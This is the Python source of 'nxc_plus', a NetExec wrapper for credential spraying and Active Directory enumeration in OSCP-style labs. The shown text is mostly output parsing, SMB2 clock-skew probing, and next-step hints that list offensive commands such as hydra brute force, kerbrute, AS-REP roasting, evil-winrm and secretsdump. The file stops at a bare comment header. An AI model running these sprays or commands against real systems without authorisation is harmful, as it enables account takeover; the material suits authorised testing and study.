#!/usr/bin/env python3
"""
nxc_plus — credential spray & enumeration wrapper around NetExec (nxc)

Runs nxc across multiple protocols and credential pairs, surfaces hits with
suggested follow-up commands, and optionally outputs a ready-to-run shell
script.  Never exploits — enumeration only.

Requires: nxc (NetExec) on PATH.  pip install netexec
"""
import argparse
import ipaddress
import json
import os
import re
import shlex
import shutil
import signal
import socket
import subprocess
import sys
import threading
import time
from concurrent.futures import ThreadPoolExecutor, as_completed, Future
from dataclasses import dataclass, field
from datetime import datetime
from enum import Enum
from typing import Iterable

# ─── Tee — mirror stdout to file ───────────────────────────────────────
_ANSI_RE = re.compile(r"\033\[[0-9;]*[mABCDEFGHJKSTfnsulh]")

# NetExec sometimes spews a multi-line Rich traceback / error (broken pipe,
# access-denied mid-enum, unsupported op). Those lines have no nxc prefix and
# no [*]/[-]/[+] marker, so _parse_nxc_findings lets them through — which once
# made a failed --shares render as "shares (106)" of traceback. Treat them as
# noise. Real share/SAM/LSA/GPP result lines never contain these tokens.
_NXC_NOISE_RE = re.compile(
    r"[│╭╮╰╯├┤❱┌┐└┘┄┈]"                     # rich traceback frame / box drawing
    r"|Traceback \(most recent call last\)"
    r"|\[Errno \d+\]"                          # OSError text
    r"|Broken pipe"
    r"|\b\w+\.py:\d+\b"                         # python source ref (connection.py:187)
    r"|^\[\d\d:\d\d:\d\d\]\s+(?:ERROR|CRITICAL)"  # nxc timestamped error line
    r"|^(?:ERROR|CRITICAL)\b"
)
def _is_nxc_noise(line: str) -> bool:
    return bool(_NXC_NOISE_RE.search(line))

def _nxc_errored(stdout: str) -> bool:
    """True when nxc emitted a hard error/traceback (not just a [-] miss)."""
    s = _ANSI_RE.sub("", stdout)
    return ("Traceback (most recent call last)" in s or "[Errno" in s
            or re.search(r"\]\s+(?:ERROR|CRITICAL)\b", s) is not None)


class Tee:
    """Mirror sys.stdout to a file with ANSI codes stripped."""
    def __init__(self, path: str) -> None:
        self._file   = open(path, "w", encoding="utf-8", errors="replace")
        self._stdout = sys.__stdout__
    def write(self, data: str) -> int:
        self._stdout.write(data)
        self._file.write(_ANSI_RE.sub("", data))
        return len(data)
    def flush(self) -> None:
        self._stdout.flush(); self._file.flush()
    def isatty(self) -> bool:
        return self._stdout.isatty()
    def fileno(self) -> int:
        return self._stdout.fileno()
    def close(self) -> None:
        sys.stdout = self._stdout
        self._file.flush(); self._file.close()


# ─── Colors ────────────────────────────────────────────────────────────
RED = GREEN = YELLOW = BLUE = CYAN = ORANGE = MAGENTA = BOLD = DIM = RESET = ""
_COLOR_CODES = {
    "RED": "\033[91m", "GREEN": "\033[92m", "YELLOW": "\033[93m",
    "BLUE": "\033[94m", "CYAN": "\033[96m", "ORANGE": "\033[38;5;208m",
    "MAGENTA": "\033[95m",
    "BOLD": "\033[1m", "DIM": "\033[2m",   "RESET": "\033[0m",
}

def configure_colors(no_color: bool) -> None:
    if no_color or not sys.stdout.isatty():
        return
    for name, code in _COLOR_CODES.items():
        globals()[name] = code


# "#" comment tags in the output — highlighted orange so labels stand out
# from the commands beneath them.
_COMMENT_RE = re.compile(r"#[^\n]*")
def hl_comment(text: str, base: str = "") -> str:
    if not ORANGE:
        return text
    return _COMMENT_RE.sub(lambda m: f"{ORANGE}{m.group(0)}{RESET}{base}", text)

# NT hash (32 hex) or LM:NT pair — highlighted orange in dumped output so the
# crackable/PtH-able hashes stand out.
_HASH_RE = re.compile(r"\b[a-fA-F0-9]{32}(?::[a-fA-F0-9]{32})?\b")
def hl_hash(text: str, base: str = "") -> str:
    if not ORANGE:
        return text
    return _HASH_RE.sub(lambda m: f"{ORANGE}{m.group(0)}{RESET}{base}", text)


# ─── Protocol config ───────────────────────────────────────────────────
ALL_PROTOCOLS      = ["smb","ssh","ldap","ftp","wmi","winrm","rdp","vnc","mssql","nfs"]
LOCAL_AUTH_PROTOS  = {"smb","wmi","winrm","rdp","mssql"}
WINDOWS_PROTOS     = {"smb","winrm","wmi","rdp","mssql","ldap"}
# nxc protocols with no -d / --local-auth flag. Passing either makes nxc print
# its global usage, which used to be parsed as one rejection per usage line.
NO_SCOPE_FLAGS     = {"ssh","ftp","nfs","vnc"}

PROTOCOL_PORTS = {
    "smb":445,"ssh":22,"ldap":389,"ftp":21,"wmi":135,
    "winrm":5985,"rdp":3389,"vnc":5900,"mssql":1433,"nfs":2049,
}

# Web-content wordlist for the directory brute-force hints: a full path, so the
# command runs from any folder. First one that exists on this machine wins.
WEB_WORDLIST = next((w for w in (
    "/usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt",
    "/usr/share/seclists/Discovery/Web-Content/common.txt",
    "/usr/share/wordlists/dirb/common.txt",
) if os.path.exists(w)), "/usr/share/wordlists/dirb/common.txt")


def web_hint(port: int, tls: bool = False, note: str = "") -> str:
    """Next-step line for a web service on any port."""
    url = f"{'https' if tls else 'http'}://{{ip}}" + ("" if port in (80, 443) else f":{port}")
    k = " -k" if tls else ""
    return (f"web: whatweb {url}; gobuster dir -u {url}{k} -w {WEB_WORDLIST} -x php,txt,html,bak; "
            f"nikto -h {url}" + (f"  ({note})" if note else ""))


# port -> one-line OSCP next-step hint ({ip} is filled in)
PORT_HINTS = {
    21:  "anonymous login? ftp {ip}  (try anonymous:anonymous); check version for exploits",
    22:  "ssh — grab banner; brute only if you have a userlist: hydra -L u -P p ssh://{ip}",
    23:  "telnet {ip} — cleartext, grab banner",
    25:  "smtp user enum: smtp-user-enum -M VRFY -U users.txt -t {ip}",
    53:  "DNS — try zone transfer: dig axfr @{ip} {domain}",
    80:  web_hint(80),
    88:  "KERBEROS = Domain Controller. kerbrute userenum --dc {ip} -d {domain} /usr/share/seclists/Usernames/Names/names.txt; AS-REP roast",
    110: "pop3 — nc {ip} 110, try creds",
    111: "rpcbind/NFS: rpcinfo {ip}; showmount -e {ip}",
    135: "msrpc: impacket-rpcdump {ip} | grep -i ncacn",
    139: "netbios/smb: enum4linux-ng {ip}; nxc smb {ip}",
    143: "imap — nc {ip} 143",
    161: "SNMP (udp): snmpwalk -v2c -c public {ip}  (try public/private)",
    389: "ldap: nxc ldap {ip}; ldapsearch -x -H ldap://{ip} -s base namingcontexts",
    443: web_hint(443, tls=True),
    445: "SMB: nxc smb {ip} --shares; smbclient -L //{ip} -N; enum4linux-ng {ip}  (nxc3 auto-enums shares/SAM/LSA on a valid login)",
    873: "rsync: rsync -av --list-only rsync://{ip}/  (list modules, often anon-readable); then pull a module's files",
    1433:"mssql: nxc mssql {ip}; impacket-mssqlclient {user}:{pass}@{ip}  (try sa)",
    1521:"oracle TNS: odat sidguesser -s {ip}; odat all -s {ip}  (SID brute then creds)",
    2049:"NFS: showmount -e {ip}; mount -t nfs {ip}:/<share> /mnt",
    3306:"mysql: mysql -h {ip} -u root  (try no password)",
    3389:"RDP: nxc rdp {ip}; xfreerdp3 /v:{ip} /u:{user} /p:{pass} /cert:ignore",
    5432:"postgres: psql -h {ip} -U postgres",
    5900:"VNC: vncviewer {ip}  (often no/weak auth)",
    5985:"WinRM: nxc winrm {ip}; evil-winrm -i {ip} -u {user} -p {pass}",
    47001:"WinRM's second HTTPAPI listener — not a web app, gobuster finds nothing: use 5985/5986",
    5986:"WinRM/TLS: nxc winrm {ip}; evil-winrm -i {ip} -u {user} -p {pass} -S  (ignore cert)",
    6379:"redis: redis-cli -h {ip}  (often unauth); try CONFIG GET dir / module load",
    8080:web_hint(8080, note="Tomcat? /manager, default creds"),
    8443:"https-alt: whatweb https://{ip}:8443; nikto -h https://{ip}:8443  (ManageEngine/AppManager etc — check for default creds + CVEs by product/version)",
    11211:"memcached: nc {ip} 11211 then 'stats'/'version'; memcdump --servers={ip}  (unauth data)",
    27017:"mongodb: mongosh mongodb://{ip}  (often no auth); show dbs",
}

# nmap -sV service name (substring, lower-cased) -> next-step for that service on
# a NON-STANDARD port. {port} is the actual open port. Lets a service on an odd
# port (SMB on 4445, mssql on 14330, ssh on 2222 ...) still get its playbook line
# instead of just a bare "port open" — the whole point of running -sV.
SERVICE_HINTS = [
    ("microsoft-ds", "SMB on {port}: nxc smb {ip} --port {port} --shares; smbclient -L //{ip} -N -p {port}"),
    ("netbios-ssn",  "SMB on {port}: nxc smb {ip} --port {port} --shares"),
    ("ms-sql",       "mssql on {port}: nxc mssql {ip} --port {port}; impacket-mssqlclient {user}:{pass}@{ip} -port {port}  (try sa)"),
    ("ms-wbt",       "RDP on {port}: nxc rdp {ip} --port {port}; xfreerdp /v:{ip}:{port} /u:{user} /p:{pass} +clipboard"),
    ("winrm",        "winrm on {port}: nxc winrm {ip} --port {port}"),
    ("wsman",        "winrm on {port}: nxc winrm {ip} --port {port}"),
    ("ldapssl",      "ldaps on {port}: nxc ldap {ip} --port {port}; ldapsearch -x -H ldaps://{ip}:{port}"),
    ("ldap",         "ldap on {port}: nxc ldap {ip} --port {port}; ldapsearch -x -H ldap://{ip}:{port} -s base namingcontexts"),
    ("vnc",          "vnc on {port}: nxc vnc {ip} --port {port}; vncviewer {ip}::{port}"),
    ("ssh",          "ssh on {port}: ssh -p {port} {user}@{ip}; hydra -L u -P p ssh://{ip}:{port}"),
    ("ftp",          "ftp on {port}: ftp {ip} {port}  (try anonymous:anonymous)"),
    ("oracle",       "oracle TNS on {port}: odat all -s {ip} -p {port}"),
    ("mariadb",      "mysql/mariadb on {port}: mysql -h {ip} -P {port} -u root"),
    ("mysql",        "mysql on {port}: mysql -h {ip} -P {port} -u root"),
    ("postgres",     "postgres on {port}: psql -h {ip} -p {port} -U postgres"),
    ("mongod",       "mongodb on {port}: mongosh mongodb://{ip}:{port}  (often no auth)"),
    ("redis",        "redis on {port}: redis-cli -h {ip} -p {port}  (try CONFIG GET dir)"),
    ("memcache",     "memcached on {port}: nc {ip} {port} then 'stats'/'version'"),
    ("smtp",         "smtp on {port}: smtp-user-enum -M VRFY -U users.txt -t {ip} -p {port}"),
    ("snmp",         "snmp on {port}: snmpwalk -v2c -c public {ip}:{port}  (try public/private)"),
    ("telnet",       "telnet on {port}: telnet {ip} {port}  (cleartext, grab banner)"),
    ("rsync",        "rsync on {port}: rsync -av --list-only rsync://{ip}:{port}/"),
    ("rpcbind",      "rpcbind on {port}: rpcinfo {ip}; showmount -e {ip}"),
    ("nfs",          "nfs on {port}: showmount -e {ip}; mount -t nfs {ip}:/ /mnt"),
    ("kerberos",     "kerberos on {port} = DC: kerbrute userenum --dc {ip} -d {domain} names.txt; AS-REP roast"),
    ("msrpc",        "msrpc on {port}: impacket-rpcdump {ip} | grep -i ncacn"),
]


def service_hint(svc: str) -> str | None:
    """Match an nmap -sV service name to a next-step template (or None). Lets a
    service on a non-standard port get its playbook line via the service, not the
    port number."""
    s = (svc or "").lower()
    for key, tmpl in SERVICE_HINTS:
        if key in s:
            return tmpl
    return None


DEFAULT_WORKERS          = 15
DEFAULT_TARGET_WORKERS   = 3
NETEXEC_TIMEOUT          = 30
SUBPROCESS_TIMEOUT       = 45
PORT_PROBE_TIMEOUT       = 2.0
MAX_CONSECUTIVE_TIMEOUTS = 3
DEFAULT_MAX_CIDR_HOSTS   = 1024
DEFAULT_SPRAY_DELAY      = 0     # no delay by default (OSCP boxes have no lockout)
TUNNEL_WORKERS_CAP       = 5     # per-target worker ceiling over a pivot tunnel (fallback)
TUNNEL_TARGET_CAP        = 2     # parallel-target ceiling over a pivot tunnel (fallback)
# Link calibration: measure a tunnel's tolerance for concurrent connections and
# size the fan-out to it, instead of the fixed caps above.
CAL_LEVELS               = (4, 8, 16, 24, 32)   # concurrency levels to probe
CAL_SUCCESS_MIN          = 0.90  # a level is safe only if >=90% of connects land
CAL_LATENCY_INFLATION    = 3.0   # ...and p95 connect time stays within 3x baseline
CAL_LATENCY_FLOOR        = 0.75  # but never call <=this seconds "congested" (fast link)
CAL_ABS_CEIL             = 5.0   # absolute p95 ceiling, seconds
CAL_BASE_SAMPLES         = 3     # sequential connects for the baseline RTT
LOCKOUT_SAFE_MARGIN      = 1     # stay this many attempts below the lockout threshold
LOCKOUT_DEFAULT_WINDOW   = 30    # minutes to assume when a policy is read but its window isn't
CONSERVATIVE_SPRAY_DELAY = 1     # floor between rounds when the policy can't be read
CONSERVATIVE_ASSUMED_THRESHOLD = 3  # lockout threshold to assume when the policy is unreadable
NMAP_SPRAY_QUICK_TOP     = 5000   # spray's default nmap depth (top-N); hit hosts upgrade to full 65535 on a
                                  # direct link only - over a pivot tunnel even a hit host stays at top-N
                                  # (a -p- sweep through ligolo is what kills the tunnel; 30000 did too)
WORDLIST                 = "/usr/share/wordlists/rockyou.txt"
HOME                     = os.path.expanduser("~")   # for RDP /drive share, not hardcoded
# Default Windows shares — seeing these tells you nothing. ANYTHING else that is
# readable is where creds/configs/flags hide, on every box (not lab-specific).
STANDARD_SHARES          = {"ADMIN$", "C$", "D$", "E$", "F$", "G$", "IPC$",
                            "PRINT$", "SYSVOL", "NETLOGON", "FAX$", "CERTENROLL"}


# ─── Data classes ──────────────────────────────────────────────────────
class AuthType(str, Enum):
    PASSWORD = "password"
    HASH     = "hash"
    KERBEROS = "kerberos"


@dataclass(frozen=True)
class Cred:
    user: str; secret: str; auth_type: AuthType
    @property
    def is_hash(self) -> bool:     return self.auth_type == AuthType.HASH
    @property
    def is_kerberos(self) -> bool: return self.auth_type == AuthType.KERBEROS


@dataclass
class Success:
    protocol: str; local_auth: bool; domain: str; user: str
    secret: str; auth_type: AuthType
    is_admin: bool = False; is_guest: bool = False; raw_message: str = ""
    @property
    def is_hash(self) -> bool:     return self.auth_type == AuthType.HASH
    @property
    def is_kerberos(self) -> bool: return self.auth_type == AuthType.KERBEROS
    @property
    def scope(self) -> str:
        # SSH, FTP, VNC and NFS have no domain logins: an account that works
        # there is local to the box. Only Windows protocols without
        # --local-auth are domain logins.
        return "local" if (self.local_auth or self.protocol not in WINDOWS_PROTOS) else "domain"
    @property
    def label(self) -> str:  return f"{self.protocol.upper()} ({self.scope})"


@dataclass
class TargetResult:
    target: str
    real_ip: str = ""; hostname: str = ""; domain: str = ""
    is_dc: bool = False; elapsed: float = 0.0
    windows_old: bool = False                       # C:\windows.old present (old hives)
    open_protocols:   list[str]  = field(default_factory=list)
    closed_protocols: list[str]  = field(default_factory=list)
    successes:        list[Success] = field(default_factory=list)
    guests:           list[Success] = field(default_factory=list)
    anon_smb: bool = False
    anon_smb_lines:   list[str]  = field(default_factory=list)
    share_lines:      list[str]  = field(default_factory=list)   # auto-enum shares
    protocol_lines:   dict[str, list[tuple[str,str]]] = field(default_factory=dict)
    target_info: str = ""; scanned: bool = True; skipped_reason: str = ""
    target_info_proto: str = ""        # which protocol's banner target_info is
    nmap_ports: list[tuple[int,str,str]] = field(default_factory=list)  # (port, service, version)
    cred_enum:  list[tuple[str,list[str]]] = field(default_factory=list)  # credentialed enum sections
    pivot_subnets: list[str] = field(default_factory=list)   # dual-homed → hidden nets
    domain_users:  list[str] = field(default_factory=list)   # clean usernames (for spray/roast)
    plaintext:     list[str] = field(default_factory=list)   # cleartext creds from LSA/GPP
    loot_hashes:   list[str] = field(default_factory=list)   # NTLM user:rid:lm:nt:::


# ─── CME-style formatter ───────────────────────────────────────────────
_PROTO_W = 12; _IP_W = 16; _PORT_W = 7; _HOST_W = 17


# ─── Next-hop matrix ────────────────────────────────────────────────────
# After the pivot the question is small and repeatable: of the creds I hold,
# which one gets admin on the DC or MS02, and over what. --matrix answers it in
# one pass — every cred (password + hash), tried both as a domain login and
# with --local-auth, across these protocols, printed as one table + a decision.
MATRIX_PROTOS       = ["smb", "winrm", "rdp", "mssql"]   # column order
# LDAP is deliberately NOT a default column: SMB already proves whether a cred
# is a valid domain login, so a per-cred LDAP bind says nothing new and, over a
# pivot, is the slowest probe by far. LDAP's real job is the one-off BloodHound
# pull on the best cred — the decision prints that command. Add it back for a
# run with  --protocols smb,ldap,winrm,...  if you want to see the binds.
# Local-auth applies only to these; LDAP (if added) binds domain-scope only.
MATRIX_LOCAL_PROTOS = {"smb", "winrm", "wmi", "rdp", "mssql"}
# Every protocol the matrix knows how to render, in column order — used only
# when the user narrows --protocols and asks LDAP back in.
MATRIX_ALL_PROTOS   = ["smb", "winrm", "ldap", "rdp", "mssql"]

# nxc failure strings → a short matrix verdict. First hit wins, so order the
# specific ones before the generic STATUS_LOGON_FAILURE catch-all. "no-logon"
# means the secret was *accepted* but the logon type/host was refused — the
# cred is valid, it just can't come in this way (e.g. no Remote Management).
_MATRIX_REASONS: list[tuple[str, str]] = [
    ("STATUS_ACCOUNT_DISABLED",       "disabled"),
    ("STATUS_ACCOUNT_LOCKED_OUT",     "locked"),
    ("STATUS_ACCOUNT_LOCKED",         "locked"),
    ("STATUS_PASSWORD_EXPIRED",       "expired"),
    ("STATUS_PASSWORD_MUST_CHANGE",   "expired"),
    ("STATUS_ACCOUNT_EXPIRED",        "expired"),
    ("STATUS_LOGON_TYPE_NOT_GRANTED", "no-logon"),
    ("STATUS_ACCOUNT_RESTRICTION",    "no-logon"),
    ("STATUS_INVALID_LOGON_HOURS",    "no-logon"),
    ("STATUS_INVALID_WORKSTATION",    "no-logon"),
    ("STATUS_LOGON_FAILURE",          "fail"),
    ("STATUS_NO_LOGON_SERVERS",       "fail"),
]


# Groups whose direct membership changes what a domain cred is worth. The
# memberOf attribute lists DIRECT groups only: a user who is DA through a
# nested group shows the outer group here, which is why the line prints the
# groups themselves and not only the verdict.
PRIV_GROUPS = {
    "domain admins": "DOMAIN ADMIN",
    "enterprise admins": "ENTERPRISE ADMIN",
    "administrators": "built-in Administrators (DC local admin)",
    "schema admins": "Schema Admins",
    "account operators": "Account Operators (can reset most users' passwords)",
    "backup operators": "Backup Operators (can read NTDS.dit via a backup)",
    "server operators": "Server Operators (service control on DCs)",
    "print operators": "Print Operators (driver load on DCs)",
    "dnsadmins": "DnsAdmins (DLL load on the DNS server)",
    "group policy creator owners": "GPO creators",
    "remote management users": "Remote Management Users (WinRM shell, not admin)",
    "remote desktop users": "Remote Desktop Users (RDP shell, not admin)",
}


def parse_scope(stdout: str) -> tuple[list[str], int | None]:
    """(direct groups, adminCount) from `nxc ldap --query "(sAMAccountName=u)"
    "memberOf adminCount"`: every memberOf value is a DN whose first CN is
    the group; the user's own DN sits on the 'Response for object' line and
    is skipped."""
    groups: list[str] = []
    admin_count = None
    for raw in (stdout or "").splitlines():
        if "Response for object" in raw:
            continue
        m = re.search(r"\badminCount\s+(\d+)", raw)
        if m:
            admin_count = int(m.group(1))
            continue
        g = re.search(r"CN=([^,]+),", raw)
        if g and g.group(1) not in groups:
            groups.append(g.group(1))
    return groups, admin_count


def scope_verdict(groups: list[str], admin_count: int | None) -> tuple[str, str]:
    """(marker, text) for one domain cred: the strongest privileged group it
    is a direct member of, else a plain domain user. adminCount=1 with no
    such group means a protected group reached through nesting."""
    hits = [PRIV_GROUPS[g.lower()] for g in groups if g.lower() in PRIV_GROUPS]
    if any(h.startswith(("DOMAIN ADMIN", "ENTERPRISE ADMIN")) for h in hits):
        return "[!]", "DOMAIN ADMIN — admin on the DC: secretsdump -just-dc, done"
    if hits:
        return "[+]", "privileged domain user — " + "; ".join(hits)
    if admin_count == 1:
        return "[+]", ("adminCount=1 with no privileged direct group: a protected group "
                       "through nesting — read the full chain in BloodHound")
    return "[*]", "plain domain user — valid everywhere, admin nowhere by itself"


def _matrix_reason(msg: str) -> str:
    up = msg.upper()
    for needle, verdict in _MATRIX_REASONS:
        if needle in up:
            return verdict
    return "fail"


@dataclass
class MatrixCell:
    # admin|valid|guest|no-logon|disabled|locked|expired|fail|timeout|na
    status: str = "na"
    reason: str = ""      # raw nxc message, kept for -v
    raw: str = ""         # the winning [+]/[-] line
    @property
    def is_valid(self) -> bool:
        # The secret is proven good: it logged in (admin/shell/valid) or the box
        # accepted it and only refused the logon type (no-logon).
        return self.status in ("admin", "shell", "valid", "no-logon")

def _cme_prefix(proto: str, ip: str, port: int|str, hostname: str) -> str:
    return (f"{proto.upper():<{_PROTO_W}}"
            f"{ip:<{_IP_W}}"
            f"{str(port):<{_PORT_W}}"
            f"{(hostname or ip)[:(_HOST_W-1)]:<{_HOST_W}}")

def cme_line(proto,ip,port,hostname,marker,msg,color="") -> str:
    prefix = _cme_prefix(proto,ip,port,hostname)
    body   = f"{marker} {msg}"
    return f"{prefix}{color}{body}{RESET}" if color else f"{prefix}{body}"

import textwrap

def _wrap(text: str, indent: int, width: int|None = None) -> list[str]:
    """Wrap plain text to the terminal, every line indented the same."""
    # textwrap's width includes the indent it adds, so pass the full width
    width = max(indent + 30, width or _SEP_W)
    return textwrap.wrap(text, width=width,
                         initial_indent=" " * indent, subsequent_indent=" " * indent,
                         break_long_words=False, break_on_hyphens=False) or [" " * indent]

_HINT_LABEL = re.compile(r"^([A-Za-z][\w /+-]{0,24}?):\s+(.*)$")

def _split_hint(hint: str) -> tuple[str, list[str]]:
    """'web: whatweb u; gobuster ...; nikto ...  (note)'  ->  ('web', [cmd, cmd, cmd (note)])
    One command per line reads; three on one line wraps into soup."""
    label, rest = "", hint.strip()
    m = _HINT_LABEL.match(rest)
    if m and not m.group(1).lower().startswith(("http", "https")):
        label, rest = m.group(1).strip(), m.group(2).strip()
    note = ""
    nm = re.search(r"\s{2,}\(([^()]*)\)\s*$", rest)
    if nm:
        note, rest = nm.group(1), rest[:nm.start()].rstrip()
    cmds = [c.strip() for c in re.split(r";\s+(?=[A-Za-z])", rest) if c.strip()]
    if note and cmds:
        cmds[-1] = f"{cmds[-1]}   # {note}"
    return label, cmds


def _marker_color(marker: str) -> str:
    return {"[+]":GREEN,"[-]":RED,"[*]":CYAN,"[!]":YELLOW}.get(marker,"")

def print_cme(proto,ip,port,hostname,marker,msg) -> None:
    print(cme_line(proto,ip,port,hostname,marker,msg,color=_marker_color(marker)),flush=True)

def print_info(marker: str, msg: str, indent: int = 0) -> None:
    color = _marker_color(marker)
    body  = f"{'  '*indent}{marker} {hl_comment(msg, color)}"
    print(f"{color}{body}{RESET}" if color else body, flush=True)

_SEP_W = min(max(shutil.get_terminal_size((100, 24)).columns, 64), 140)
_SEP = f"{DIM}{'─'*_SEP_W}{RESET}"


# ─── nxc output parsing ────────────────────────────────────────────────
def parse_nxc_line(line: str) -> tuple[str|None,str]:
    for m in ("[+]","[-]","[*]","[!]"):
        idx = line.find(m)
        if idx != -1:
            return m, line[idx+4:].strip()
    return None, line.strip()

_SUCCESS_FLAG = re.compile(r"\s*\((pwn3d!?|guest|admin[^()]*)\)", re.I)

def parse_success_message(msg: str) -> tuple[str,str,str,bool,bool]:
    cleaned = msg.strip()
    is_admin = is_guest = False
    # The flag is not always last. nxc ssh on Windows prints
    #   user:pass (Pwn3d!) with UAC - Windows - Shell access!
    # and the old end-anchored match missed it, so the one protocol that had
    # just proven admin rights was shown as a plain valid user.
    # nxc ssh appends its shell verdict after the secret, flag or not:
    #   user:pass Linux - Shell access!     user:pass Network Devices
    # Without stripping it the secret came out as "pass Linux - Shell access!".
    cleaned = re.sub(r"\s*(with UAC - )?(Windows|Linux|Network Devices)( - Shell access!)?\s*$",
                     "", cleaned)
    m = _SUCCESS_FLAG.search(cleaned)
    if m:
        flag = m.group(1).lower()
        if   "guest" in flag:                 is_guest = True
        elif "pwn3d" in flag or "adm" in flag: is_admin = True
        cleaned = cleaned[:m.start()].rstrip()
    cleaned = re.sub(r"\s*\([^()]*\)\s*$", "", cleaned).rstrip()   # e.g. (keyfile: ...)
    if not cleaned or ":" not in cleaned:
        return "", cleaned, "", is_admin, is_guest
    head, secret = cleaned.split(":", 1)
    if "\\" in head:
        domain, user = head.split("\\", 1)
    else:
        domain, user = "", head
    return domain.strip(), user.strip(), secret, is_admin, is_guest

def extract_ipv4(text: str) -> str|None:
    m = re.search(r"\b\d{1,3}(?:\.\d{1,3}){3}\b", text)
    return m.group(0) if m else None

def looks_like_dc(info: str) -> bool:
    if not info: return False
    m = re.search(r"name:([^\s)]+)", info, re.IGNORECASE)
    if not m: return False
    return bool(re.search(r"\bdc\d*\b|^dc|pdc|addc", m.group(1).lower()))

def extract_ssh_hostname(info: str) -> str:
    """Extract hostname from SSH banners if possible."""
    patterns = [
        r"name:([^\s)]+)",
        r"hostname[:=]\s*([^\s]+)",
        r"server[:=]\s*([^\s]+)",
    ]
    for pattern in patterns:
        m = re.search(pattern, info, re.IGNORECASE)
        if m:
            return m.group(1).upper()
    return ""

def extract_hostname(info: str) -> str:
    if not info:
        return ""
    m = re.search(r"name:([^\s)]+)", info, re.IGNORECASE)
    if m:
        return m.group(1).upper()
    return extract_ssh_hostname(info)

def extract_domain(info: str) -> str:
    # The NetBIOS/local name sits on "(local)" lines and is NOT the Kerberos
    # realm. Skip those so we keep the FQDN (e.g. corp.local), not the short name.
    if "(local)" in info.lower():
        return ""
    m = re.search(r"domain:([^\s)]+)", info, re.IGNORECASE)
    return m.group(1) if m else ""


# ─── Shell-safe quoting ────────────────────────────────────────────────
def q(v: str|None) -> str:
    if v is None or v == "": return "''"
    return shlex.quote(str(v))


def _route_to(ip: str) -> tuple[str, str]:
    """(interface, gateway) the kernel would use to reach ip, or ("", "")."""
    try:
        out = subprocess.run(["ip", "route", "get", ip], capture_output=True,
                             text=True, timeout=3).stdout
    except (OSError, subprocess.SubprocessError):
        return "", ""
    dev = re.search(r"\bdev\s+(\S+)", out)
    via = re.search(r"\bvia\s+(\S+)", out)
    return (dev.group(1) if dev else ""), (via.group(1) if via else "")


# ─── Clock skew: the DC's time from one SMB2 negotiate ───────────────────
# A lab DC keeps the time its snapshot was built with (no NTP, and it is the
# domain's time authority), so Kerberos from Kali fails with KRB_AP_ERR_SKEW
# past five minutes. The SMB2 NEGOTIATE response carries the server's
# SystemTime: one unauthenticated packet gives the exact offset, and the
# fix is `faketime -f '+<skew>s'` in front of the Kerberos tool - never a
# system clock change, which drops every TLS session (VPN, ligolo) on Kali.
KERB_SKEW_TOLERANCE = 300
_FILETIME_EPOCH = 11644473600


def smb2_server_time(host: str, port: int = 445, timeout: float = 5.0) -> float | None:
    """The server's clock (unix epoch seconds) from an SMB2 NEGOTIATE, or
    None when the host does not speak SMB2 (Samba 3, SMB1-only) or is down."""
    import struct, uuid
    hdr = (b"\xfeSMB" + struct.pack("<HHIHHIIQIIQ", 64, 0, 0, 0, 1, 0, 0, 0, 0, 0, 0) + b"\x00" * 16)
    body = struct.pack("<HHHHI", 36, 2, 1, 0, 0) + uuid.uuid4().bytes + struct.pack("<Q", 0) + struct.pack("<HH", 0x0202, 0x0210)
    pkt = hdr + body
    try:
        with socket.create_connection((host, port), timeout=timeout) as s:
            s.sendall(struct.pack(">I", len(pkt)) + pkt)
            s.settimeout(timeout)
            data = b""
            while len(data) < 4 + 64 + 48:
                chunk = s.recv(4096)
                if not chunk:
                    break
                data += chunk
    except (OSError, socket.timeout):
        return None
    if len(data) < 4 + 64 + 48 or data[4:8] != b"\xfeSMB":
        return None
    resp = data[4 + 64:]
    try:
        system_time = struct.unpack_from("<Q", resp, 40)[0]      # 8 + Guid(16) + Capabilities + 3 sizes
    except struct.error:
        return None
    if not system_time:
        return None
    return system_time / 1e7 - _FILETIME_EPOCH


def clock_skew(host: str) -> int | None:
    """Seconds the host's clock is AHEAD of this box (negative: behind)."""
    t = smb2_server_time(host)
    return None if t is None else int(round(t - time.time()))


def faketime_prefix(skew: int | None) -> str:
    """'faketime -f '+25199s' ' when the skew breaks Kerberos, else ''."""
    if skew is None or abs(skew) <= KERB_SKEW_TOLERANCE:
        return ""
    return f"faketime -f '{skew:+d}s' "


def _route_specific(ip: str) -> bool:
    """True when a route other than the default one covers ip - a connected
    subnet, a VPN route, a pivot route. False when only the default gateway
    would carry it: for a private internal address that means 'no path from
    here', which is what a missing ligolo tunnel looks like."""
    try:
        out = subprocess.run(["ip", "route", "show", "to", "match", ip],
                             capture_output=True, text=True, timeout=3).stdout
    except (OSError, subprocess.SubprocessError):
        return True
    return any(ln.strip() and not ln.startswith("default") for ln in out.splitlines())


_SYS_NET = "/sys/class/net"


def _is_pivot_dev(dev: str) -> bool:
    """A pivot tunnel: ligolo / tun1+ / tap / wg / ppp by name, or any tun/tap
    device whatever it is called - ligolo-ng lets you name the interface
    (int_net, intnet ...), and the kernel marks every tun/tap device with
    /sys/class/net/<dev>/tun_flags. The exam VPN on tun0 is not a pivot."""
    if not dev or dev == "tun0":
        return False
    if re.match(r"(ligolo|tun|tap|wg|ppp)", dev):
        return True
    return os.path.exists(os.path.join(_SYS_NET, dev, "tun_flags"))


def _iface_down(dev: str) -> bool:
    """True only when the kernel reports the interface operationally DOWN.
    TUN devices commonly report 'unknown' while perfectly up, so only an
    explicit 'down' counts — a healthy tunnel is never a false positive."""
    if not dev:
        return False
    try:
        with open(os.path.join(_SYS_NET, dev, "operstate")) as fh:
            return fh.read().strip().lower() == "down"
    except OSError:
        return False


def _nxc_noise(text: str) -> str | None:
    """nxc wrote something about itself instead of a result. Returns a short
    reason, or None when stderr looks like real per-credential output.
    - usage text: a flag that protocol does not take
    - a Python traceback: nxc crashed (seen: FileExistsError from a race in
      its --log file creation when several nxc start at once)"""
    t = (text or "").lstrip()
    head = t[:400].lower()
    if head.startswith("usage: nxc") or "error: unrecognized arguments" in head or "error: argument" in head:
        return "nxc printed its usage (a flag this protocol does not take)"
    if "traceback (most recent call last)" in t.lower():
        last = [ln.strip() for ln in t.strip().splitlines() if ln.strip()][-1]
        return f"nxc crashed: {last[:90]}"
    return None


def _is_nxc_usage(text: str) -> bool:
    return _nxc_noise(text) is not None


# ─── Honest privilege label ────────────────────────────────────────────
# What nxc's "Pwn3d!" actually proves, per protocol. On smb and wmi it means
# administrative access. On winrm and rdp it means the account may log in
# interactively, which the Remote Management Users / Remote Desktop Users
# groups grant to accounts that are NOT administrators. Calling all of them
# "LOCAL ADMIN" claimed a privilege the output never showed.
